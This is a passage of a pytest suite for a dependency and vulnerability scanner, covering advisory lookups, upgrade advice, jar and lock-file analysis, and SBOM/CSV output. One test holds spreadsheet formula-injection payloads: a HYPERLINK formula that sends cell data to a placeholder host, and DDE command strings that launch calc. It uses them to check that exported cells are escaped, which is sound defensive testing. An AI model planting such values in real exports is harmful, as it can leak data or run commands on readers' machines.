        "g%3A%22org.example%22": {"response": {"docs": [{"g": "org.example", "a": "lib"},
                                                         {"g": "org.example", "a": "lib-extras"}]}},
        "querybatch": batch, "/v1/vulns/": lambda m, url, b: related[url.rsplit("/", 1)[1]]})
    report = crosscheck(result, load_other(str(other)), Net(cache_dir=tmp_path / "cc", transport=transport,
                                                            sleep=lambda s: None))
    verdicts = {x["id"]: (x["class"], x["detail"]) for x in report["only_theirs"]}
    assert verdicts["CVE-2023-7001"][0] == "confirmed" and "GHSA-rel1" in verdicts["CVE-2023-7001"][1]
    assert verdicts["CVE-2023-7002"][0] == "same-project-other-module"
    assert "org.example:lib-extras" in verdicts["CVE-2023-7002"][1]
    assert sum("g%3A%22org.example%22" in url for _, url, _ in transport.calls) == 1


def test_upgrade_advice_names_the_nearest_release_outside_the_advisories(tmp_path, delivery):
    result, _ = run(tmp_path, delivery, ScriptedTransport(routes()))
    named = {c["name"]: c for c in result["components"]}
    lib = named["org.example:lib"]["upgrade"]
    # 2.0-RC1 is newer but a release candidate.
    assert (lib["verdict"], lib["target"], lib["clears"]) == ("upgrade", "1.1", ["CVE-2023-0001"])
    assert lib["versions_source"] == {"source": "maven-metadata.xml", "repositories": [maven.CENTRAL]}
    codec = named["io.netty:netty-codec-http"]["upgrade"]
    # Two records of CVE-2023-0002 disagree (4.1.77.Final, 9.9): the one that covers more decides.
    assert (codec["verdict"], codec["target"]) == ("no-published-fix", None)
    assert codec["fix_versions_not_published"] == [{"id": "CVE-2023-0002", "fixed": "9.9"}]
    assert [c["code"] for c in codec["caveats"]] == ["embedded-in-host"]
    assert result["summary"]["upgrades"] == {"by_verdict": {"upgrade": 1, "no-published-fix": 1},
                                             "fix_versions_not_published": 1, "families": 0}
    assert "upgrade_versions_not_checked" not in result["summary"]["incomplete"]
    summary = render_summary(result)
    assert "CVE-2023-0001        org.example:lib 1.0, upgrade to 1.1 KEV" in summary
    assert "upgrades     upgrade on the same line 1, no published fix 1; 1 advisory names a fixed version that " \
           "is not published" in summary
    codec["caveats"].append(upgrades.caveat("local-version-list", as_of="2026-10-01"))
    assert "1 advisory names a fixed version that is not in the local hash index, which does not tell whether it was published" in render_summary(result)
    out = tmp_path / "out"
    write_all(result, out)
    rows = {r.split(",")[1]: r for r in (out / "components.csv").read_text("utf-8-sig").splitlines()}
    assert rows["name"].endswith(",upgrade,upgrade family,brought in by,vulnerabilities as a product,why no license")
    assert rows["org.example:lib"].endswith(",upgrade 1.1,,,,")
    assert {"name": "binwitness:upgrade", "value": "upgrade 1.1"} in next(
        c for c in cyclonedx(result)["components"] if c["name"] == "lib")["properties"]
    # A member of a release family: the family's advice leads, so the column alone does not split the family.
    named["org.example:lib"]["upgrade_family"] = "org.example@1.0"
    result["upgrade_families"] = [{"family": "org.example@1.0", "group": "org.example", "version": "1.0",
                                   "members": [named["org.example:lib"]["purl"], "pkg:maven/org.example/b@1.0"],
                                   "verdict": "upgrade", "target": "1.2", "remaining": ["CVE-2023-0009"], "clears": [], "introduced": [],
                                   "caveats": [], "per_member": []}]
    write_all(result, out)
    rows = {r.split(",")[1]: r for r in (out / "components.csv").read_text("utf-8-sig").splitlines()}
    assert rows["org.example:lib"].endswith(",upgrade 1.2 (1 remain) with its family (alone: upgrade 1.1),"
                                            "org.example@1.0 (2 artifacts): upgrade 1.2 (1 remain),,,")


def test_without_upgrade_advice_no_version_list_or_package_query_is_fetched(tmp_path, delivery):
    transport = ScriptedTransport(routes())
    result, _ = run(tmp_path, delivery, transport, upgrades=False)
    assert not any("maven-metadata.xml" in url or url.endswith("/v1/query") for _, url, _ in transport.calls)
    assert not any("upgrade" in c for c in result["components"])
    assert result["options"]["upgrades"] is False and result["summary"]["upgrades"]["by_verdict"] == {}
    assert "fixed in 1.1 KEV" in render_summary(result) and "upgrades " not in render_summary(result)


def test_the_summary_counts_the_findings_it_does_not_list(tmp_path, delivery):
    result, _ = run(tmp_path, delivery, ScriptedTransport(routes()))
    lines = render_summary(result).splitlines()
    at = lines.index("vulns        2 distinct: critical 1, medium 1, known exploited 1")
    assert lines[at + 1].startswith("  critical CVE-2023-0001        org.example:lib 1.0, upgrade to 1.1")
    assert lines[at + 2] == "  ... medium 1 not listed here (vulnerabilities.csv)"


def test_the_classes_of_a_library_shaded_into_a_jar_are_told_by_their_package(monkeypatch):
    import types
    from binwitness import fixes, nvd, scan as scanning
    monkeypatch.setattr(scanning, "entries", lambda facts: facts)
    host_entries = {f"io/acme/net/{path}.class": (0, 0) for path in (
        "codec/mqtt/MqttEncoder", "codec/socksx/v4/Socks4ClientDecoder", "codec/ByteToMessageDecoder",
        "ssl/SslHandler", "codec/xml/XmlFrameDecoder")}
    jars = {"aa": types.SimpleNamespace(facts=host_entries)}

    def item(name, files=(), contained_in=()):
        return {"purl": f"pkg:maven/io.acme/{name}@4.1", "name": f"io.acme:{name}", "files": list(files),
                "contained_in": list(contained_in)}
    host = item("net-all", [{"sha1": "aa"}])
    mqtt, codec, socks, handler = (item(n, contained_in=["net-all-4.1.jar"])
                                   for n in ("net-codec-mqtt", "net-codec", "net-codec-socks", "net-handler"))
    xml, other_xml = item("net-codec-xml", contained_in=["net-all-4.1.jar"]), \
        item("acme-codec-xml", contained_in=["net-all-4.1.jar"])
    gone = item("net-buffer", contained_in=["net-other-4.1.jar"])
    libraries = [mqtt, codec, socks, handler, xml, other_xml]
    hosts = {library["purl"]: {"aa"} for library in libraries}
    hosts[gone["purl"]] = {"bb"}
    listings = scanning._Listings(jars, hosts, [host, *libraries, gone])
    # The deeper mqtt match takes precedence over codec.
    assert listings.of(mqtt) == {"io/acme/net/codec/mqtt/MqttEncoder.class"}
    assert listings.of(codec) == {"io/acme/net/codec/ByteToMessageDecoder.class",
                                  "io/acme/net/codec/socksx/v4/Socks4ClientDecoder.class"}
    # No component matches ssl, and socks does not match socksx.
    assert listings.of(socks) == set() and listings.of(handler) == set()
    assert listings.unsure(socks) == {"io/acme/net/ssl/SslHandler.class", "io/acme/net/codec/xml/XmlFrameDecoder.class"}
    # Nor is one that two libraries are found for.
    assert listings.of(xml) == set() and listings.of(other_xml) == set()
    assert listings.of(host) == set(host_entries) and listings.unsure(host) == set()
    # A host whose entries are unknown tells nothing of what is shaded into it.
    assert listings.of(gone) is None and listings.unsure(gone) == set()
    assert listings.has_class("MqttEncoder") and not listings.has_class("Socks4Server")

    # The fix's classes in a library's share, or in the host's unowned part, are not missing from it.
    mqtt_fix, socks_fix = ["io.acme.net.codec.mqtt.MqttEncoder"], ["io.acme.net.codec.socksx.v4.Socks4ClientDecoder"]
    assert fixes.held(mqtt_fix, listings.of(mqtt)) == mqtt_fix and fixes.held(mqtt_fix, listings.of(socks)) == []
    assert fixes.held(mqtt_fix, listings.unsure(socks)) == []
    assert fixes.held(socks_fix, listings.of(socks)) == [] and fixes.held(socks_fix, listings.of(codec)) == socks_fix
    # Nor are the classes a record names: may the jar hold one of them, none counts as missing.
    named = nvd.Naming.of({"description": "XmlFrameDecoder and ByteToMessageDecoder let a peer read memory."})
    assert named.placed(listings.of(socks), listings.unsure(socks)) == ([], [])
    assert named.placed(listings.of(mqtt), listings.unsure(mqtt)) == ([], [])
    assert named.placed(listings.of(codec), listings.unsure(codec)) == (["ByteToMessageDecoder"], [])
    assert nvd.Naming.of({"description": "ByteToMessageDecoder lets a peer read memory."}).placed(
        listings.of(mqtt)) == ([], ["ByteToMessageDecoder"])


def short_batch(method, url, body):
    return {"results": querybatch(method, url, body)["results"][:1]}


@pytest.mark.parametrize("overrides, unchecked", [
    ({"querybatch": None}, None),
    ({"querybatch": short_batch}, None),
    ({"querybatch": {"results": "busy"}}, None),
    ({"/v1/vulns/": None}, 2),
])
def test_an_answer_osv_does_not_give_in_full_is_not_taken_for_none_found(tmp_path, delivery, overrides, unchecked):
    whole, _ = run(tmp_path / "whole", delivery, ScriptedTransport(routes()))
    assert whole["summary"]["incomplete"] == {}
    result, _ = run(tmp_path, delivery, ScriptedTransport(routes(**overrides)))
    expected = len(result["components"]) if unchecked is None else unchecked
    assert result["summary"]["incomplete"]["vulnerabilities_not_checked"] == expected
    assert any(w.startswith("OSV") for w in result["warnings"])


def test_an_answer_that_cannot_be_used_is_not_kept_for_the_next_scan(tmp_path, delivery):
    """Kept, one element that is none would leave the same package unchecked until the entry expires."""
    whole, _ = run(tmp_path / "whole", delivery, ScriptedTransport(routes()))

    def odd_element(method, url, body):
        answer = querybatch(method, url, body)
        return {"results": [{"error": "busy"}, *answer["results"][1:]]}
    for answer in (odd_element, None):
        first, _ = run(tmp_path, delivery, ScriptedTransport(routes(querybatch=answer)))
        assert first["summary"]["incomplete"]["vulnerabilities_not_checked"]
    again, _ = run(tmp_path, delivery, ScriptedTransport(routes()))
    assert again["summary"]["incomplete"] == {} and again["vulnerabilities"] == whole["vulnerabilities"]


def test_the_record_of_another_advisory_is_no_answer(tmp_path, delivery):
    asked = next(iter(RECORDS))
    routed = routes(**{f"/v1/vulns/{asked}": {**RECORDS[asked], "id": "GHSA-zzzz"}})
    routed = {f"/v1/vulns/{asked}": routed.pop(f"/v1/vulns/{asked}"), **routed}
    result, _ = run(tmp_path, delivery, ScriptedTransport(routed))
    assert "GHSA-zzzz" not in json.dumps(result["vulnerabilities"]) and result["summary"]["incomplete"]["vulnerabilities_not_checked"]
    again, _ = run(tmp_path, delivery, ScriptedTransport(routes()))
    assert again["summary"]["incomplete"] == {}


def test_commits_are_not_given_as_versions_that_fix():
    from binwitness.vulns import fixed_versions
    record = {"affected": [{"package": {"ecosystem": "Maven", "name": "g:a"}, "ranges": [
        {"type": "GIT", "events": [{"introduced": "0"}, {"fixed": "4f1c2e7a9b"}]},
        {"type": "ECOSYSTEM", "events": [{"introduced": "0"}, {"fixed": "1.2.3"}]}]}]}
    assert fixed_versions(record, "maven", "g:a") == ["1.2.3"]


def test_a_file_name_that_is_not_utf8_does_not_cost_the_result(tmp_path):
    from binwitness.output import write_all
    delivery = tmp_path / "delivery"
    delivery.mkdir()
    # What a name with the byte FF reads as on Linux, and a name with half a surrogate pair on Windows.
    name = "lib-\udcff-1.0.jar"
    try:
        (delivery / name).write_bytes(PUBLISHED)
    except (OSError, ValueError):
        pytest.skip("the file system takes only names that are Unicode")
    (delivery / "package-lock.json").write_text(
        '{"lockfileVersion": 3, "packages": {"node_modules/a\\ud800b": {"version": "1.0.0"}, '
        '"node_modules/kept": {"version": "1.0.0"}}}', "utf-8")
    result, _ = run(tmp_path, delivery, ScriptedTransport(routes()))
    located = [c for c in result["components"] if c["name"] == "org.example:lib"]
    assert located and located[0]["locations"] == ["delivery/lib-�-1.0.jar"]
    assert [c["name"] for c in result["components"] if c["ecosystem"] == "npm"] == ["kept"]
    written = write_all(result, tmp_path / "out")
    assert all(path.stat().st_size for path in written)
    assert "lib-�-1.0.jar" in written[0].read_text("utf-8")
    render_summary(result).encode("utf-8")


def test_cells_a_spreadsheet_would_run_are_written_as_text(tmp_path, delivery):
    import csv
    from binwitness.output import write_all
    record = {**RECORDS["GHSA-aaaa"], "summary": "=HYPERLINK(\"http://x/\"&A1, \"details\")"}
    result, _ = run(tmp_path, delivery, ScriptedTransport(routes(**{
        "/v1/vulns/": lambda m, url, b: {**RECORDS, "GHSA-aaaa": record}[url.rsplit("/", 1)[1]]})))
    result["components"][0]["locations"][0] = "+cmd|' /C calc'!A0.jar"
    result["components"].append({**result["components"][0], "ecosystem": "npm", "name": "@babel/core",
                                 "purl": "pkg:npm/%40babel/core@7.0.0", "locations": ["@SUM(1+1)*cmd|' /C calc'!A0"]})
    paths = write_all(result, tmp_path / "out")
    cells = [cell for path in paths if path.suffix == ".csv"
             for row in csv.reader(path.open(encoding="utf-8-sig", newline="")) for cell in row]
    assert not [cell for cell in cells if cell[:1] in ("=", "+", "-", "\t", "\r")]
    assert "'=HYPERLINK(\"http://x/\"&A1, \"details\")" in cells and "'+cmd|' /C calc'!A0.jar" in cells
    assert "'@SUM(1+1)*cmd|' /C calc'!A0" in cells
    # A scoped npm name is a name, and stays one for whoever reads the table by program.
    assert "@babel/core" in cells


def test_licenses_a_registry_gives_side_by_side_are_all_in_the_cyclonedx_document(tmp_path, delivery):
    result, _ = run(tmp_path, delivery, ScriptedTransport(routes(**{
        "/systems/maven/packages/": {"licenses": ["Apache-2.0", "EPL-2.0 OR GPL-2.0-only"]}})))
    stated = {tuple(c["license"]["expressions"]) for c in result["components"] if c["license"].get("expressions")}
    assert ("Apache-2.0", "EPL-2.0 OR GPL-2.0-only") in stated
    assert {"expression": "Apache-2.0 OR (EPL-2.0 OR GPL-2.0-only)"} in [
        entry for c in cyclonedx(result)["components"] for entry in c.get("licenses", [])]


@pytest.mark.parametrize("offline", [False, True])
def test_what_a_jar_no_repository_publishes_holds_is_reported(tmp_path, offline):
    script = b"/*! jQuery v1.8.0 | (c) jQuery */\n" + b"var a=1;" * 400
    application = make_zip({
        "META-INF/maven/com.vendor/app/pom.properties": "groupId=com.vendor\nartifactId=app\nversion=1.0\n",
        "x/A.class": b"\xca\xfe", "BOOT-INF/classes/static/js/jquery.min.js": script,
        "BOOT-INF/lib/mystery.jar": make_zip({"q/Q.class": b"\xca\xfe\x01"})})
    delivery = tmp_path / "delivery"
    delivery.mkdir()
    (delivery / "app-1.0.jar").write_bytes(application)
    net = Net(cache_dir=tmp_path / "cache", transport=ScriptedTransport(routes()), sleep=lambda s: None,
              offline=offline)
    result = scan([delivery], net, Options(), log=lambda m: None)
    assert [c["name"] for c in result["components"] if c["confidence"] == "declared"] == ["com.vendor:app"]
    assert [u["filename"] for u in result["unidentified"]] == ["mystery.jar"]
    scripts = result["summary"]["scripts"]
    assert sum(scripts.values()) + result["summary"]["incomplete"].get("scripts_not_looked_up", 0) >= 1


def test_inputs_of_one_name_keep_their_locations_apart(tmp_path):
    for folder, content in (("first", b"one"), ("second", b"two")):
        (tmp_path / folder).mkdir()
        (tmp_path / folder / "app.war").write_bytes(make_zip({"WEB-INF/lib/inner-1.0.jar": make_jar(extra={"p/A.class": content})}))
    inputs = [tmp_path / "first" / "app.war", tmp_path / "second" / "app.war"]
    result = scan(inputs, Net(cache_dir=tmp_path / "cache", offline=True, transport=ScriptedTransport({})),
                  Options(lookup="local", vulnerabilities=False), log=lambda message: None)
    locations = sorted(location for entry in result["unidentified"] for location in entry["locations"])
    assert [location.split("!")[0] for location in locations] == ["first/app.war", "second/app.war"]
    alone = scan(inputs[:1], Net(cache_dir=tmp_path / "cache", offline=True, transport=ScriptedTransport({})),
                 Options(lookup="local", vulnerabilities=False), log=lambda message: None)
    assert [e["locations"] for e in alone["unidentified"]] == [["app.war!/WEB-INF/lib/inner-1.0.jar"]]


@pytest.mark.parametrize("answer", [None, [], False, {}, {"vulnerabilities": []}])
def test_a_kev_catalog_answer_that_is_not_a_catalog_is_reported_unavailable(tmp_path, delivery, answer):
    result, _ = run(tmp_path, delivery, ScriptedTransport(routes(known_exploited=answer)))
    assert result["summary"]["incomplete"].get("kev_catalog_unavailable") == 1
    assert any("CISA KEV catalog unavailable" in w for w in result["warnings"])


@pytest.mark.parametrize("answer", [None, {}, False])
def test_crosscheck_reports_lookup_failed_when_github_advisories_answer_is_not_a_list(tmp_path, answer):
    from binwitness.crosscheck import classify
    net = Net(cache_dir=tmp_path / "cache", transport=ScriptedTransport({"api.github.com": answer}),
              sleep=lambda s: None)
    kind, detail = classify(net, "maven", "org.example:lib", "1.0", "CVE-2023-9999", [], None)
    assert kind == "lookup-failed" and detail


def offline_inventory(tmp_path, paths, **options):
    return scan(paths, Net(cache_dir=tmp_path / "cache", offline=True),
                Options(licenses=False, vulnerabilities=False, **options), log=lambda message: None)


@pytest.mark.parametrize("installed, scope", [
    ("web/node_modules/ws/package.json", "dev"),                    # what the lock file above it says
    ("web/packages/site/node_modules/ws/package.json", "dev"),      # a workspace of its project
    ("web/examples/shop/node_modules/ws/package.json", "unknown"),  # a project of its own below it
    ("web/packages/old/node_modules/ws/package.json", "unknown"),   # left out of the workspaces
    ("server/node_modules/ws/package.json", "unknown"),             # another project's, which may ship it
    ("website/node_modules/ws/package.json", "unknown"),
])
def test_an_installed_package_is_for_development_only_if_a_lock_file_above_it_says_so(tmp_path, installed, scope):
    lock = {"lockfileVersion": 3, "packages": {"node_modules/ws": {"version": "8.0.0", "dev": True}}}
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip({"web/package-lock.json": json.dumps(lock),
                               "web/package.json": '{"workspaces": ["./packages/*", "!packages/old"]}',
                               installed: '{"name": "ws", "version": "8.0.0"}'}))
    component, = offline_inventory(tmp_path, [path])["components"]
    assert component["scope"] == scope and len(component["locations"]) == 2


def test_a_lock_file_given_by_itself_says_nothing_of_what_another_input_installed(tmp_path):
    lock = tmp_path / "package-lock.json"
    lock.write_text(json.dumps({"lockfileVersion": 3, "packages": {"node_modules/ws": {"version": "8.0.0", "dev": True}}}))
    image = tmp_path / "production.zip"
    image.write_bytes(make_zip({"srv/node_modules/ws/package.json": '{"name": "ws", "version": "8.0.0"}'}))
    component, = offline_inventory(tmp_path, [lock, image])["components"]
    assert component["scope"] == "unknown" and len(component["locations"]) == 2
    component, = offline_inventory(tmp_path, [lock])["components"]
    assert component["scope"] == "dev"


@pytest.mark.parametrize("site, scope", [
    ("app/.venv/lib/python3.12/site-packages", "dev"), ("app/lib/python3.12/site-packages", "dev"),
    ("app/venv/Lib/site-packages", "dev"), ("app/worker/.venv/lib/python3.12/site-packages", "unknown"),
    ("usr/local/lib/python3.12/site-packages", "unknown")])
def test_an_installed_python_package_is_for_development_only_beside_its_lock_file(tmp_path, site, scope):
    lock = {"default": {}, "develop": {"demo": {"version": "==1.0"}}}
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip({"app/Pipfile.lock": json.dumps(lock),
                               f"{site}/demo-1.0.dist-info/METADATA": "Name: demo\nVersion: 1.0\n",
                               f"{site}/demo-1.0.dist-info/INSTALLER": "pip\n"}))
    component, = offline_inventory(tmp_path, [path])["components"]
    assert component["scope"] == scope and len(component["locations"]) == 2


def test_a_first_party_jar_keeps_its_only_shaded_library(tmp_path):
    path = tmp_path / "acme-service.jar"
    path.write_bytes(make_jar("org.other", "inner", "1", {
        "META-INF/maven/org.other/inner/pom.xml": "<project/>"}))
    result = offline_inventory(tmp_path, [path], first_party_jars=("acme-",))
    host, = result["first_party"]
    assert host["coordinate"] is None and "dependencies" not in host
    inner, = result["components"]
    assert inner["name"] == "org.other:inner" and inner["contained_in"] == [path.name] and not inner["files"]


@pytest.mark.parametrize("prefix", ["io.net", "io.net."])
def test_first_party_groups_match_whole_segments(tmp_path, prefix, monkeypatch):
    searched = []
    monkeypatch.setattr(maven, "find_by_class", lambda net, name, versions, artifacts: searched.append(name) or [])
    path = tmp_path / "release.zip"
    path.write_bytes(make_zip({
        "renamed.jar": make_jar("io.net", "app", "1"),
        "app-1.jar": make_jar("io.net.app", "app", "1", {
            "META-INF/maven/io.netty/inner/pom.properties": "groupId=io.netty\nartifactId=inner\nversion=1"}),
        "other-1.jar": make_jar("io.netty", "other", "1"),
        "private-1.jar": make_jar(extra={"io/net/Private.class": "code"}),
        "public-1.jar": make_jar(extra={"io/netty/Public.class": "code"})}))
    result = offline_inventory(tmp_path, [path], first_party_groups=(prefix,), class_search=True)
    assert searched == ["io.netty.Public"]
    assert [item["coordinate"] for item in result["first_party"]] == ["io.net.app:app:1", "io.net:app:1"]
    assert [item["name"] for item in result["components"]] == ["io.netty:inner", "io.netty:other"]


def test_all_names_of_one_jar_count_for_first_party_and_pom_selection(tmp_path):
    path = tmp_path / "delivery.zip"
    jar = make_jar("org.other", "lib", "1", {
        "META-INF/maven/com.acme/acme-app/pom.properties": "groupId=com.acme\nartifactId=acme-app\nversion=2",
        "META-INF/maven/com.acme/acme-app/pom.xml": "<project/>"})
    path.write_bytes(make_zip({"a/copy.jar": jar, "b/acme-app-2.jar": jar, "c/local-app.jar": jar}))
    result = offline_inventory(tmp_path, [path], first_party_jars=("local-",))
    host, = result["first_party"]
    assert host["coordinate"] == "com.acme:acme-app:2" and len(host["locations"]) == 3
    assert host["dependencies"]["declared"] == []
    assert [item["name"] for item in result["components"]] == ["org.other:lib"]


def test_backslash_zip_entries_use_the_same_paths_everywhere(tmp_path):
    from binwitness.jar import entries, jar_facts
    path = tmp_path / "windows.zip"
    inner = make_zip({r"META-INF\maven\org.example\app\pom.properties":
                      "groupId=org.example\nartifactId=app\nversion=1", r"BOOT-INF\classes\app\Main.class": "code"})
    path.write_bytes(make_zip({r"WEB-INF\lib\app-1.jar": inner,
                               r"node_modules\pkg\package.json": '{"name":"pkg","version":"1.0"}',
                               r"jdk\release": "", r"jdk\lib\modules": "", r"jdk\lib\jrt-fs.jar": PUBLISHED}))
    result = offline_inventory(tmp_path, [path], first_party_jars=("app-",))
    assert [item["name"] for item in result["components"]] == ["pkg"]
    host, = result["first_party"]
    assert host["coordinate"] == "org.example:app:1" and host["locations"] == ["windows.zip!/WEB-INF/lib/app-1.jar"]
    code = reachability.Unit("app-1.jar")
    facts = jar_facts("app-1.jar", inner, collect=code)
    assert code.packed == "BOOT-INF" and "BOOT-INF/classes/app/Main.class" in entries(facts)


def test_duplicate_inputs_and_dot_have_distinct_relative_sbom_roots(tmp_path, monkeypatch):
    from pathlib import Path
    from binwitness.output import spdx
    paths = []
    for folder in ("a/dist", "b/dist", "c"):
        path = tmp_path / folder / "app.war"
        path.parent.mkdir(parents=True)
        library = make_jar("org.lib", f"dep-{len(paths)}", "1.0")
        path.write_bytes(make_zip({"WEB-INF/lib/dep.jar": library}))
        paths.append(path)
    current = tmp_path / "current"
    current.mkdir()
    (current / "lib.jar").write_bytes(PUBLISHED)
    monkeypatch.chdir(current)
    result = offline_inventory(tmp_path, [*paths, Path(".")])
    names = ["a/dist/app.war", "b/dist/app.war", "c/app.war", "current"]
    assert [item["name"] for item in result["inputs"]] == names
    assert {location for item in result["components"] for location in item["locations"]} == {
        *(name + "!/WEB-INF/lib/dep.jar" for name in names[:3]), "current/lib.jar"}
    roots = [node for node in cyclonedx(result)["dependencies"] if node["ref"].startswith("input:")]
    assert len(roots) == 4 and all(len(node["dependsOn"]) == 1 for node in roots)
    assert len([edge for edge in spdx(result)["relationships"] if edge["relationshipType"] == "CONTAINS"]) == 4


def test_input_ownership_uses_the_longest_matching_label():
    from binwitness.dependencies import input_of
    assert input_of("a/app.war!/lib.jar", ["a", "a/app.war", "b/app.war"]) == 1


def test_crosscheck_pairs_ghsa_and_aliases_without_case(tmp_path, monkeypatch):
    monkeypatch.setattr("binwitness.crosscheck.github_token", lambda: None)
    ghsa = "GHSA-xpw8-rcwv-8f8p"
    other = tmp_path / "other.csv"
    other.write_text("component,version,vulnerability\ng:a,1,GHSA-XPW8-RCWV-8F8P\ng:a,1,ghsa-abcd-abcd-abcd\n"
                     "g:a,1,GHSA-ONLY-ONLY-ONLY\n", encoding="utf-8")
    table = {ghsa: {"aliases": [], "severity": "HIGH", "published": ""},
             "CVE-2026-1000": {"aliases": ["GHSA-Abcd-Abcd-Abcd"], "severity": "HIGH", "published": ""}}
    component = {"ecosystem": "maven", "name": "g:a", "version": "1", "purl": "pkg:maven/g/a@1",
                 "files": [], "contained_in": [], "vulnerabilities": list(table)}
    transport = ScriptedTransport()
    report = crosscheck({"components": [component], "vulnerabilities": table}, load_other(str(other)),
                        Net(cache_dir=tmp_path, transport=transport))
    assert {finding["id"] for finding in report["both"]} == set(table)
    assert not report["only_ours"] and [finding["id"] for finding in report["only_theirs"]] == ["GHSA-ONLY-ONLY-ONLY"]
    assert [url for _, url, _ in transport.calls] == ["https://api.github.com/advisories/GHSA-only-only-only"]


@pytest.mark.parametrize("primary,alias,expected", [
    (">= 1 < 2", "", "range-unreadable"), ("", "< 1", "version-not-affected"), ("> 2", "<= 138", "confirmed")])
def test_crosscheck_considers_all_names_and_readable_ranges(tmp_path, primary, alias, expected):
    from binwitness.crosscheck import classify
    records = [{"vulnerabilities": [{"package": {"ecosystem": "maven", "name": name},
                                     "vulnerable_version_range": expression}
                                    for name, expression in (("new:lib", primary), ("old:lib", alias))]}]
    net = Net(cache_dir=tmp_path, transport=ScriptedTransport({"api.github.com": records}))
    assert classify(net, "maven", "new:lib", "1.38", "CVE-2025-1202", [], None, [("old:lib", "138")])[0] == expected


@pytest.mark.parametrize("answer", [{"results": None}, {"results": [
    {"version": {"versionKey": {"system": "MAVEN", "name": "bad", "version": "1"}}}]}])
def test_malformed_hash_lookup_fails(tmp_path, answer):
    net = Net(cache_dir=tmp_path, transport=ScriptedTransport({"deps.dev": answer}))
    with pytest.raises(NetError):
        maven.lookup_hash(net, "00" * 20, "x.jar")


@pytest.mark.parametrize("lookup,arguments", [(maven.lookup_hash, ("00" * 20, "x.jar")),
                                             (maven.find_by_class, ("x.Foo", ["1"])),
                                             (maven.find_artifacts_by_class, ("x.Foo",)),
                                             (maven.group_artifacts, ("x",))])
def test_null_search_response_fails(tmp_path, lookup, arguments):
    net = Net(cache_dir=tmp_path, transport=ScriptedTransport({"solrsearch": {"response": None}}))
    with pytest.raises(NetError):
        lookup(net, *arguments)


def test_published_checksum_needs_a_digest(tmp_path):
    def status(body):
        net = Net(cache_dir=tmp_path / hashlib.sha256(body).hexdigest(), transport=ScriptedTransport({".sha1": body}))
        return maven.published_status(net, ("g", "x", "1"), "x.jar", "ab" * 20)[0]
    assert status(b"SHA1(x.jar)= " + b"AB" * 20) == "identical"
    for body in (b"<html>error</html>", b"a" * 41, b"<html>" + b"ab" * 20 + b"</html>"):
        with pytest.raises(NetError, match="not a SHA-1 checksum"):
            status(body)


def test_null_cyclonedx_purl_is_reported(tmp_path):
    other = tmp_path / "other.json"
    other.write_text(json.dumps({"components": [{"purl": None}, {"purl": "pkg:maven/g/a@1"}]}), encoding="utf-8")
    with pytest.warns(UserWarning, match="purl"):
        assert load_other(str(other)) == {("maven", "g:a", "1"): set()}


def test_unreadable_cited_record_fails_lookup(tmp_path):
    from binwitness.crosscheck import classify
    net = Net(cache_dir=tmp_path, transport=ScriptedTransport({"api.github.com": []}))
    records = [{"id": "GHSA-test", "aliases": ["CVE-2025-1234"], "affected": None}]
    kind, detail = classify(net, "maven", "g:a", "1", "CVE-2025-1234", [], None, group_advisories=lambda group: records)
    assert kind == "lookup-failed" and "affected" in detail


def test_repeated_page_preserves_hits_and_marks_incomplete(tmp_path):
    from binwitness import vulns
    pages = iter([{"results": [{"vulns": [{"id": "GHSA-test"}], "next_page_token": "again"}]},
                  {"next_page_token": "again"}])
    net = Net(cache_dir=tmp_path, transport=ScriptedTransport({"/vulns/": {"id": "GHSA-test"}}))
    net.post_json = lambda *args, **kind: next(pages)
    package = ("maven", "g:a", "1")
    results, failures, incomplete = vulns.query(net, [package])
    assert results[package] == [{"id": "GHSA-test"}] and incomplete == {package}
    assert "page token" in failures[0]


def test_a_question_that_could_not_be_answered_leaves_the_answers_to_the_others(tmp_path):
    """One question is for 500 packages. The answer to another one is kept, though something is incomplete by then."""
    from binwitness import vulns
    asked = []

    def batch(method, url, body):
        asked.append(len(json.loads(body)["queries"]))
        return {"results": [{}] * asked[-1]} if asked[-1] < 500 else {"results": []}
    net = Net(cache_dir=tmp_path, transport=ScriptedTransport({"querybatch": batch}), sleep=lambda seconds: None)
    packages = [("maven", "g:a", str(number)) for number in range(501)]
    assert vulns.query(net, packages)[2] == set(packages[:500])
    once = asked.count(1)
    vulns.query(net, packages)
    assert once == asked.count(1) == 1 and asked.count(500) > 1


def test_a_page_that_leads_to_itself_is_asked_for_again_the_next_time(tmp_path):
    from binwitness import vulns
    pages = [{"next_page_token": "again"}, {"vulns": [{"id": "GHSA-last"}]}]
    net = Net(cache_dir=tmp_path, transport=ScriptedTransport({"/v1/query": lambda method, url, body: pages.pop(0)}), sleep=lambda seconds: None)
    with pytest.raises(NetError, match="page token"):
        list(vulns.later_pages(net, {}, {"next_page_token": "again"}))
    assert list(vulns.later_pages(net, {}, {"next_page_token": "again"})) == [{"vulns": [{"id": "GHSA-last"}]}]


def test_an_answer_about_a_group_that_is_no_record_fails_the_lookup(tmp_path):
    from binwitness.crosscheck import _group_advisories
    found = {"response": {"numFound": 1, "docs": [{"g": "org.example", "a": "lib"}]}}
    net = Net(cache_dir=tmp_path, transport=ScriptedTransport({"solrsearch": found, "querybatch": []}), sleep=lambda seconds: None)
    with pytest.raises(NetError):
        _group_advisories(net, "org.example")


def pom_properties(artifact, version, group="org.example"):
    return f"META-INF/maven/{group}/{artifact}/pom.properties", f"groupId={group}\nartifactId={artifact}\nversion={version}\n"


def merged_jar(*entries):
    """A jar whose files are listed as given, a name more than once if it is given so."""
    buffer = io.BytesIO()
    with warnings.catch_warnings(), zipfile.ZipFile(buffer, "w") as archive:
        warnings.simplefilter("ignore")
        for name, content in entries:
            archive.writestr(name, content)
    return buffer.getvalue()


def test_a_library_merged_into_a_jar_in_two_versions_is_told(tmp_path):
    app = merged_jar(pom_properties("app", "1.0"), pom_properties("json", "2.9"), pom_properties("yaml", "1.33"), pom_properties("json", "2.11"),
                     # The same twice is one version, and of an own library nothing is told.
                     pom_properties("yaml", "1.33"), pom_properties("core", "1", "com.own"), pom_properties("core", "2", "com.own"))
    (tmp_path / "app-1.0.jar").write_bytes(app)
    result = scan([tmp_path], Net(tmp_path / "cache", transport=ScriptedTransport({})), Options(first_party_groups=("com.own",)))
    # The one listed last is what Java loads.
    assert {(c["name"], c["version"]) for c in result["components"]} == {
        ("org.example:app", "1.0"), ("org.example:json", "2.11"), ("org.example:yaml", "1.33")}
    assert result["merged_in_two_versions"] == [{"ecosystem": "maven", "package": "org.example:json", "version": "2.11", "other_versions": ["2.9"],
                                                 "locations": [f"{tmp_path.name}/app-1.0.jar"]}]
